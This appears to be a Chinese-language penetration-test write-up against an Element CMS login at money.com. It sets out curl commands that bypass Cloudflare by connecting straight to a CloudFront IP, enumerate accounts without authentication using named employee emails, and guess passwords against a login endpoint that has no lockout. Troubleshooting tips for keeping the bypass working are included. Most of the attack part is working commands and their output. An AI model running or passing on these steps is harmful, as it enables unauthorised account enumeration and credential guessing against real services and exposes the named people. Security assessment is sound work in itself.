# Element CMS 用户服务登录面：无鉴权账号枚举 + 无锁定/无限速（CloudFront 直连绕过 Cloudflare）

## 0. 环境与前置
- 目标域名：`money.com`（示例；同类 Element CMS 部署同构）
- 边缘：CloudFront，已知边缘 IP `13.33.67.115`
- 前置：Cloudflare 在前，直连域名会触发 managed challenge
- 全部请求带 `--noproxy '*'`，否则本机代理会把流量拉回 Cloudflare

## 1. 通道与指纹自检
```bash
curl -sk -D - -o /dev/null --noproxy '*' \
  --resolve money.com:443:13.33.67.115 https://money.com/

# 期望响应头：
#   Server: nginx/1.24.0
#   x-powered-by: Element
# 不应出现：server: cloudflare / cf-ray
# 出现 403 + cf-ray  => 通道失败
```

## 2. 账号枚举（未鉴权）
```bash
curl -sk --noproxy '*' --resolve money.com:443:13.33.67.115 \
  -H 'Content-Type: application/json' \
  -d '{"email":"adam.hardy@money.com"}' \
  https://money.com/user/api/signin_state
```
返回三态（均 HTTP 200）：

| 响应 | 含义 | 后续动作 |
|---|---|---|
| `{"status":"success","data":{"state":"email"}}` | 已注册、口令登录 | 可做口令审计 |
| `{"status":"success","data":{"state":"not_exists"}}` | 未注册 | 跳过 |
| `{"status":"success","data":{"state":"oauth"}}` | 已注册、Google SSO | 排除，口令猜测无效 |

实测：
```json
{"email":"adam.hardy@money.com"} -> {"state":"email"}
{"email":"test@example.com"}     -> {"state":"not_exists"}
{"email":"mike.ayers@money.com"} -> {"state":"oauth"}
```

## 3. 登录面无锁定 / 无限速
```bash
curl -sk --noproxy '*' --resolve money.com:443:13.33.67.115 \
  -H 'Content-Type: application/json' \
  -d '{"email":"adam.hardy@money.com","password":"Money2025!"}' \
  https://money.com/user/api/signin
```
每次返回：
```http
HTTP/1.1 200 OK
{"status":"fail","error":"Invalid email or password."}
```
- 连续 20+ 次（累计约 34 次）无 429
- 无账号锁定提示
- 无验证码 / 无挑战

=> 无频率限制、无锁定，构成可无限次尝试的在线口令面。

## 4. 通道对照（证明绕过有效）
| 通道 | 结果 |
|---|---|
| 环境代理（经 Cloudflare） | 403 managed challenge，响应带 `cf-ray` |
| `--noproxy '*' --resolve ...:13.33.67.115`（直连 CloudFront） | 200，正常 JSON，无任何挑战 |

## 5. 失败排查
- **403 + cf-ray**：`--resolve` 未生效，或 shell 里有 `http_proxy/https_proxy` 未被 `--noproxy '*'` 覆盖。
- **404 / HTML**：Host 或 SNI 不是目标域名；注意边缘做路径归一化，`/x//y` 之类的双斜杠会改变路由行为（可用来确认命中的是哪层）。
- **全部 not_exists**：邮箱域名或接口前缀不对。
- **全部 oauth**：该批邮箱均为 SSO 员工。

## 6. 结论边界
本次对 `adam.hardy@money.com` 尝试 28 个常见口令**未命中**，未获取会话。
成立的 finding 是：**未鉴权账号枚举 + 登录接口无锁定/无限速 + Cloudflare 挑战可经 CloudFront 直连绕过**，
而不是"存在弱口令"。
